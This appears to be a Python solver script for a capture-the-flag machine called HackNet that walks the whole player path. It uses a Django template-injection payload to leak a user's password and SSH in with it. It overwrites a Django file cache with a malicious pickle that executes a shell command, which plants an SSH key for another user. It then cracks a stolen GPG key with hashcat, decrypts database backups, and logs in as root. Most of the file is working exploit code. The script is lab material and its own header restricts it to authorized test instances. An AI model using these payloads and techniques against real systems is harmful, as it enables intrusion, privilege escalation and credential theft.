#!/usr/bin/env python3
"""Independent, network-only HackNet player-path verifier.

Run only against a disposable HackNet instance you are authorized to test.
The script uses the player's HTTP, SSH and SFTP access; it does not inspect
Docker, target mounts, the target database, or root-only target files.
"""
from __future__ import annotations

import argparse
import hashlib
import html
import io
import os
import pickle
import re
import shlex
import shutil
import subprocess
import sys
import time
import zlib
from pathlib import Path
from urllib.parse import urlsplit

import paramiko
import requests


FLAG_RE = re.compile(r"TTP\{[a-z2-7]{16}\}")
WEB_PAYLOAD = "{{ users.values }}"
SANDY_MARKER = "/home/sandy/.local/share/.cache/assessment.marker"
PRIVATE_KEY_PATH = "/home/sandy/.gnupg/private-keys-v1.d/armored_key.asc"
BACKUP_DIR = "/var/www/HackNet/backups"


def require_flag(value: str, stage: str) -> str:
    value = value.strip()
    if not FLAG_RE.fullmatch(value):
        raise RuntimeError(f"{stage}: recovered value is not a valid TTP Flag")
    return value


def run_local(command: list[str], *, timeout: int = 120) -> subprocess.CompletedProcess[str]:
    result = subprocess.run(command, text=True, capture_output=True, timeout=timeout)
    if result.returncode != 0:
        detail = (result.stderr or result.stdout)[-3000:]
        raise RuntimeError(f"Command failed ({result.returncode}): {shlex.join(command)}\n{detail}")
    return result


def ssh_connect(
    host: str,
    port: int,
    username: str,
    *,
    password: str | None = None,
    pkey: paramiko.PKey | None = None,
    timeout: int = 12,
) -> paramiko.SSHClient:
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(
        hostname=host,
        port=port,
        username=username,
        password=password,
        pkey=pkey,
        timeout=timeout,
        auth_timeout=timeout,
        banner_timeout=timeout,
        allow_agent=False,
        look_for_keys=False,
    )
    return client


def ssh_output(client: paramiko.SSHClient, command: str, *, timeout: int = 20) -> str:
    _stdin, stdout, stderr = client.exec_command(command, timeout=timeout)
    output = stdout.read().decode("utf-8", errors="replace")
    error = stderr.read().decode("utf-8", errors="replace")
    status = stdout.channel.recv_exit_status()
    if status != 0:
        raise RuntimeError(f"Remote command failed ({status}): {command}\n{error[-2000:]}")
    return output.strip()


def csrf(session: requests.Session) -> str:
    token = session.cookies.get("csrftoken")
    if not token:
        raise RuntimeError("The application did not issue a CSRF cookie")
    return token


def register_and_login(
    session: requests.Session,
    base_url: str,
    timeout: int,
) -> tuple[str, str]:
    suffix = hashlib.sha256(os.urandom(24)).hexdigest()[:12]
    email = f"player-{suffix}@trytopwn.test"
    username = f"ttp-player-{suffix}"
    password = "0xdf"

    response = session.get(f"{base_url}/register", timeout=timeout)
    if response.status_code != 200:
        raise RuntimeError(f"Registration page returned HTTP {response.status_code}")
    response = session.post(
        f"{base_url}/register",
        data={
            "csrfmiddlewaretoken": csrf(session),
            "email": email,
            "username": username,
            "password": password,
        },
        headers={"Referer": f"http://{session.headers['Host']}/register"},
        timeout=timeout,
    )
    if response.status_code != 200 or "User created" not in response.text:
        raise RuntimeError("Could not create the temporary player account")

    response = session.get(f"{base_url}/login", timeout=timeout)
    if response.status_code != 200:
        raise RuntimeError(f"Login page returned HTTP {response.status_code}")
    response = session.post(
        f"{base_url}/login",
        data={
            "csrfmiddlewaretoken": csrf(session),
            "email": email,
            "password": password,
        },
        headers={"Referer": f"http://{session.headers['Host']}/login"},
        allow_redirects=False,
        timeout=timeout,
    )
    if response.status_code != 302 or response.headers.get("Location") != "/profile":
        raise RuntimeError("The temporary player account could not sign in")
    return email, username


def recover_web_record(
    session: requests.Session,
    base_url: str,
    email: str,
    timeout: int,
) -> tuple[str, str]:
    response = session.get(f"{base_url}/profile/edit", timeout=timeout)
    if response.status_code != 200:
        raise RuntimeError("The profile editor could not be opened")

    response = session.post(
        f"{base_url}/profile/edit",
        data={
            "csrfmiddlewaretoken": csrf(session),
            "email": email,
            "username": WEB_PAYLOAD,
            "about": "",
            "is_public": "on",
        },
        files={"picture": ("", b"", "application/octet-stream")},
        headers={"Referer": f"http://{session.headers['Host']}/profile/edit"},
        allow_redirects=False,
        timeout=timeout,
    )
    if response.status_code != 302:
        raise RuntimeError("The vulnerable profile edit did not save the template expression")

    response = session.get(f"{base_url}/likes/23", timeout=timeout)
    if response.status_code != 200 or "backdoor_bandit" not in html.unescape(response.text):
        raise RuntimeError("The initial Mikey-only Post #23 likes panel was not rendered")

    response = session.post(
        f"{base_url}/like/23",
        data={"csrfmiddlewaretoken": csrf(session)},
        headers={
            "Referer": f"http://{session.headers['Host']}/explore",
            "X-Requested-With": "XMLHttpRequest",
        },
        timeout=timeout,
    )
    if response.status_code != 200 or response.json().get("liked") is not True:
        raise RuntimeError("The temporary player could not like Post #23")

    response = session.get(f"{base_url}/likes/23", timeout=timeout)
    if response.status_code != 200:
        raise RuntimeError("The Post #23 likes panel could not be refreshed")

    rendered = html.unescape(response.text)
    if "backdoor_bandit" not in rendered or "moderation_note" not in rendered:
        raise RuntimeError("The real likes template did not expose the Mikey member record")

    password_match = re.search(
        r"'username': 'backdoor_bandit', 'password': '([^']+)'",
        rendered,
    )
    if not password_match:
        raise RuntimeError("The Mikey account password was not present in the rendered QuerySet")

    flags = FLAG_RE.findall(rendered)
    if len(flags) != 1:
        raise RuntimeError("The Mikey record did not expose exactly one Web checkpoint Flag")

    return require_flag(flags[0], "Web"), password_match.group(1)


def cache_header_path(mikey: paramiko.SSHClient, http_host: str) -> str:
    # Ask the target's installed Django backend for its exact FileBasedCache path.
    code = (
        "import django; django.setup(); "
        "from django.conf import settings; "
        "from django.test import RequestFactory; "
        "from django.utils.cache import _generate_cache_header_key; "
        "from django.core.cache import caches; "
        f"request=RequestFactory().get('/explore', HTTP_HOST={http_host!r}); "
        "key=_generate_cache_header_key(settings.CACHE_MIDDLEWARE_KEY_PREFIX, request); "
        "print(caches['default']._key_to_file(key))"
    )
    command = (
        "cd /var/www/HackNet && "
        "DJANGO_SETTINGS_MODULE=HackNet.settings /opt/venv/bin/python -c "
        + shlex.quote(code)
    )
    path = ssh_output(mikey, command)
    if not path.startswith("/var/tmp/django_cache/") or not path.endswith(".djcache"):
        raise RuntimeError(f"Django returned an unexpected cache path: {path}")
    return path

class CachePayload:
    """Execute the authorized SSH-key installation, then return a cache miss."""

    def __init__(self, command: str):
        self.command = command

    def __reduce__(self):
        expression = f"__import__('os').system({self.command!r}) or None"
        return eval, (expression,)


def install_sandy_key_via_cache(
    mikey: paramiko.SSHClient,
    session: requests.Session,
    base_url: str,
    http_host: str,
    ssh_host: str,
    ssh_port: int,
    timeout: int,
) -> tuple[paramiko.SSHClient, str, str, str]:
    response = session.get(f"{base_url}/explore", timeout=timeout)
    if response.status_code != 200:
        raise RuntimeError(f"Explore cache priming returned HTTP {response.status_code}")

    key = paramiko.Ed25519Key.generate()
    comment = "ttp-hacknet-" + hashlib.sha256(os.urandom(16)).hexdigest()[:12]
    public_key = f"{key.get_name()} {key.get_base64()} {comment}"
    command = (
        "mkdir -p /home/sandy/.ssh && printf '%s\\n' "
        + shlex.quote(public_key)
        + " >> /home/sandy/.ssh/authorized_keys && chmod 0600 /home/sandy/.ssh/authorized_keys"
    )

    remote_path = cache_header_path(mikey, http_host)
    backup_path = remote_path + ".ttp-backup"
    expiry = time.time() + 120
    cache_blob = (
        pickle.dumps(expiry, protocol=4)
        + zlib.compress(pickle.dumps(CachePayload(command), protocol=4))
    )

    sftp = mikey.open_sftp()
    try:
        try:
            sftp.stat(remote_path)
        except OSError as error:
            raise RuntimeError(
                "The real Django /explore cache Header Registry file was not created"
            ) from error
        try:
            sftp.remove(backup_path)
        except OSError:
            pass
        sftp.rename(remote_path, backup_path)
        sftp.putfo(io.BytesIO(cache_blob), remote_path, file_size=len(cache_blob))
        sftp.chmod(remote_path, 0o644)
    finally:
        sftp.close()

    trigger = session.get(f"{base_url}/explore", timeout=timeout)
    if trigger.status_code != 200:
        raise RuntimeError(
            f"The cache Header Registry payload did not leave Explore healthy (HTTP {trigger.status_code})"
        )

    last_error: Exception | None = None
    for _ in range(12):
        try:
            sandy = ssh_connect(ssh_host, ssh_port, "sandy", pkey=key, timeout=timeout)
            sftp = mikey.open_sftp()
            try:
                sftp.remove(backup_path)
            except OSError:
                pass
            finally:
                sftp.close()
            return sandy, comment, remote_path, backup_path
        except Exception as error:
            last_error = error
            time.sleep(2)

    raise RuntimeError(f"Sandy SSH public-key authentication failed: {last_error}")


def download_file(sftp: paramiko.SFTPClient, remote: str, local: Path) -> None:
    sftp.get(remote, str(local))


def recover_gpg_passphrase(key_file: Path, workdir: Path, wordlist_arg: str) -> str:
    gpg2john = shutil.which("gpg2john")
    hashcat = shutil.which("hashcat")
    gpg = shutil.which("gpg")
    if not gpg2john or not hashcat or not gpg:
        raise RuntimeError(
            "The GPG stage requires gpg, gpg2john (John the Ripper Jumbo), and hashcat."
        )

    wordlist = Path(wordlist_arg).expanduser()
    if not wordlist.is_file() and Path(str(wordlist) + ".gz").is_file():
        wordlist = Path(str(wordlist) + ".gz")
    if not wordlist.is_file():
        raise RuntimeError(f"Wordlist not found: {wordlist}")

    if wordlist.suffix == ".gz":
        import gzip

        expanded = workdir / "rockyou.txt"
        with gzip.open(wordlist, "rb") as source, expanded.open("wb") as target:
            shutil.copyfileobj(source, target)
        wordlist = expanded

    extracted = run_local([gpg2john, str(key_file)])
    candidates = [line.strip() for line in extracted.stdout.splitlines() if "$gpg$" in line]
    if not candidates:
        raise RuntimeError("gpg2john did not recognize the exported OpenPGP private key")

    hash_value = "$gpg$" + candidates[0].split("$gpg$", 1)[1].split()[0]
    hash_file = workdir / "sandy-gpg.hash"
    pot_file = workdir / "hashcat.potfile"
    hash_file.write_text(hash_value + "\n", encoding="utf-8")

    subprocess.run(
        [
            hashcat,
            "-m",
            "17010",
            "-a",
            "0",
            "--potfile-path",
            str(pot_file),
            "--quiet",
            str(hash_file),
            str(wordlist),
        ],
        text=True,
        capture_output=True,
        timeout=900,
    )
    shown = subprocess.run(
        [
            hashcat,
            "--show",
            "-m",
            "17010",
            "--potfile-path",
            str(pot_file),
            str(hash_file),
        ],
        text=True,
        capture_output=True,
        timeout=60,
    )
    for line in shown.stdout.splitlines():
        if "$gpg$" in line and ":" in line:
            return line.rsplit(":", 1)[1]

    detail = (shown.stderr or shown.stdout)[-2500:]
    raise RuntimeError(f"Hashcat did not recover the GPG passphrase.\n{detail}")


def decrypt_backups(
    key_file: Path,
    backups: list[Path],
    workdir: Path,
    passphrase: str,
) -> tuple[str, str]:
    gpg = shutil.which("gpg")
    if not gpg:
        raise RuntimeError("gpg is required to decrypt the SQL snapshots")

    gnupg_home = workdir / "gnupg"
    gnupg_home.mkdir(mode=0o700, exist_ok=True)
    os.chmod(gnupg_home, 0o700)
    run_local([gpg, "--batch", "--homedir", str(gnupg_home), "--import", str(key_file)])

    decrypted: list[Path] = []
    for encrypted in backups:
        output = workdir / (encrypted.stem + ".sql")
        run_local(
            [
                gpg,
                "--batch",
                "--yes",
                "--homedir",
                str(gnupg_home),
                "--pinentry-mode",
                "loopback",
                "--passphrase",
                passphrase,
                "--output",
                str(output),
                "--decrypt",
                str(encrypted),
            ],
            timeout=120,
        )
        decrypted.append(output)

    baseline = decrypted[0].read_text(encoding="utf-8", errors="replace")
    second = decrypted[1].read_text(encoding="utf-8", errors="replace")
    third = decrypted[2].read_text(encoding="utf-8", errors="replace")

    backup_match = re.search(r"Backup review marker: (TTP\{[a-z2-7]{16}\})", second)
    root_match = re.search(r"Here[’']s the password: ([^.]*)\. Let me know", second)
    if not backup_match or not root_match:
        raise RuntimeError("backup02 did not reveal both the archive marker and root credential")
    if backup_match.group(1) in baseline or root_match.group(1) in baseline:
        raise RuntimeError("The baseline backup unexpectedly contains an incremental secret")
    if backup_match.group(1) not in third or root_match.group(1) not in third:
        raise RuntimeError("backup03 does not preserve the backup02 incremental records")
    if "I have finished the changes. Everything is working as expected." not in third:
        raise RuntimeError("backup03 does not contain the expected follow-up message")

    return require_flag(backup_match.group(1), "Backup"), root_match.group(1)


def main() -> int:
    parser = argparse.ArgumentParser(
        description="Verify the real HackNet player path over HTTP, SSH and SFTP."
    )
    parser.add_argument("--base-url", required=True, help="Target HTTP URL, e.g. http://10.0.0.8")
    parser.add_argument("--ssh-host", help="SSH host; defaults to the hostname in --base-url")
    parser.add_argument("--ssh-port", type=int, default=22)
    parser.add_argument("--wordlist", default="/usr/share/wordlists/rockyou.txt")
    parser.add_argument("--workdir", default=".hacknet-player-path")
    parser.add_argument("--timeout", type=int, default=15)
    parser.add_argument("--stop-after", choices=("web", "user", "root"), default="root")
    args = parser.parse_args()

    base_url = args.base_url.rstrip("/")
    parsed = urlsplit(base_url)
    if parsed.scheme != "http" or not parsed.hostname or parsed.path not in ("", "/"):
        parser.error("--base-url must be an HTTP origin without a path")

    ssh_host = args.ssh_host or parsed.hostname
    workdir = Path(args.workdir).expanduser().resolve()
    workdir.mkdir(parents=True, exist_ok=True)

    # Begin with the target address only. The default Nginx vhost redirects
    # to the canonical community hostname; discover it from that real response.
    initial = requests.get(base_url + "/", allow_redirects=False, timeout=args.timeout)
    location = initial.headers.get("Location", "")
    discovered = urlsplit(location)
    if initial.status_code not in (301, 302, 307, 308) or discovered.scheme != "http" or not discovered.netloc:
        raise RuntimeError("The target did not reveal its community hostname through the initial HTTP redirect")
    http_host = discovered.netloc
    print(f"  PASS: initial target response reveals the application host {http_host}")

    session = requests.Session()
    session.headers.update(
        {
            "Host": http_host,
            "User-Agent": "TryToPwn-HackNet-Player-Path/1.0",
        }
    )
    mikey: paramiko.SSHClient | None = None
    sandy: paramiko.SSHClient | None = None
    root: paramiko.SSHClient | None = None
    cache_path: str | None = None
    cache_backup: str | None = None
    cache_triggered = False
    sandy_comment: str | None = None

    try:
        print("[1/7] Registering a temporary player and exercising the real Web SSTI...")
        email, _username = register_and_login(session, base_url, args.timeout)
        web_flag, mikey_password = recover_web_record(session, base_url, email, args.timeout)
        print("  PASS: Web checkpoint recovered from the Mikey member record")
        if args.stop_after == "web":
            print("\\nSUCCESS: the Web Challenge was completed through the real player path.")
            return 0

        print("[2/7] Authenticating to OpenSSH as Mikey and reading the User Flag...")
        mikey = ssh_connect(
            ssh_host,
            args.ssh_port,
            "mikey",
            password=mikey_password,
            timeout=args.timeout,
        )
        user_flag = require_flag(
            ssh_output(mikey, "cat /home/mikey/user.txt"),
            "User",
        )
        print("  PASS: Mikey SSH and User Flag")
        if args.stop_after == "user":
            print("\\nSUCCESS: the cumulative Web and User Challenge was completed through the real player path.")
            return 0

        print("[3/7] Replacing Django's real cache Header Registry as Mikey...")
        sandy, sandy_comment, cache_path, cache_backup = install_sandy_key_via_cache(
            mikey,
            session,
            base_url,
            http_host,
            ssh_host,
            args.ssh_port,
            args.timeout,
        )
        cache_triggered = True
        sandy_flag = require_flag(ssh_output(sandy, f"cat {SANDY_MARKER}"), "Sandy")
        print("  PASS: FileBasedCache pickle execution as Sandy and Sandy checkpoint")

        print("[4/7] Retrieving Sandy's protected GPG key and three encrypted SQL snapshots...")
        sftp = sandy.open_sftp()
        try:
            key_file = workdir / "armored_key.asc"
            download_file(sftp, PRIVATE_KEY_PATH, key_file)
            backup_files = []
            for number in ("01", "02", "03"):
                local = workdir / f"backup{number}.sql.gpg"
                download_file(sftp, f"{BACKUP_DIR}/backup{number}.sql.gpg", local)
                backup_files.append(local)
        finally:
            sftp.close()

        if not key_file.is_file() or key_file.stat().st_size == 0:
            raise RuntimeError("Sandy's armored private key was not retrieved")
        print("  PASS: Sandy GPG key and backup artifacts retrieved over SFTP")

        print("[5/7] Extracting the OpenPGP verifier and cracking its passphrase...")
        passphrase = recover_gpg_passphrase(key_file, workdir, args.wordlist)
        print("  PASS: GPG passphrase recovered offline with Hashcat mode 17010")

        print("[6/7] Decrypting and comparing the historical SQL snapshots...")
        backup_flag, root_password = decrypt_backups(
            key_file,
            backup_files,
            workdir,
            passphrase,
        )
        print("  PASS: all three backups decrypted; backup02 reveals the marker and root credential")

        print("[7/7] Authenticating as root and reading the Root Flag...")
        root = ssh_connect(
            ssh_host,
            args.ssh_port,
            "root",
            password=root_password,
            timeout=args.timeout,
        )
        root_flag = require_flag(ssh_output(root, "cat /root/root.txt"), "Root")

        flags = [web_flag, user_flag, sandy_flag, backup_flag, root_flag]
        if len(set(flags)) != 5:
            raise RuntimeError("The five checkpoint Flags are not distinct")

        print("\nSUCCESS: all five HackNet Flags were recovered through the real player path.")
        print(f"Artifacts retained in: {workdir}")
        return 0
    finally:
        if mikey is not None and cache_path and cache_backup:
            try:
                sftp = mikey.open_sftp()
                try:
                    if not cache_triggered:
                        try:
                            sftp.remove(cache_path)
                        except OSError:
                            pass
                        try:
                            sftp.rename(cache_backup, cache_path)
                        except OSError:
                            pass
                    else:
                        try:
                            sftp.remove(cache_backup)
                        except OSError:
                            pass
                finally:
                    sftp.close()
            except Exception:
                pass

        if sandy is not None and sandy_comment:
            try:
                auth = "/home/sandy/.ssh/authorized_keys"
                temporary = f"/home/sandy/.ssh/authorized_keys.{sandy_comment}"
                cleanup = (
                    f"if [ -f {auth} ]; then "
                    f"grep -Fv -- {shlex.quote(sandy_comment)} {auth} > {temporary} || true; "
                    f"if [ -s {temporary} ]; then mv {temporary} {auth} && chmod 0600 {auth}; "
                    f"else rm -f {temporary} {auth}; fi; fi"
                )
                ssh_output(sandy, cleanup)
            except Exception:
                pass

        for client in (root, sandy, mikey):
            if client is not None:
                client.close()
        session.close()


if __name__ == "__main__":
    try:
        raise SystemExit(main())
    except Exception as error:
        print(f"FAIL: {error}", file=sys.stderr)
        raise SystemExit(1)
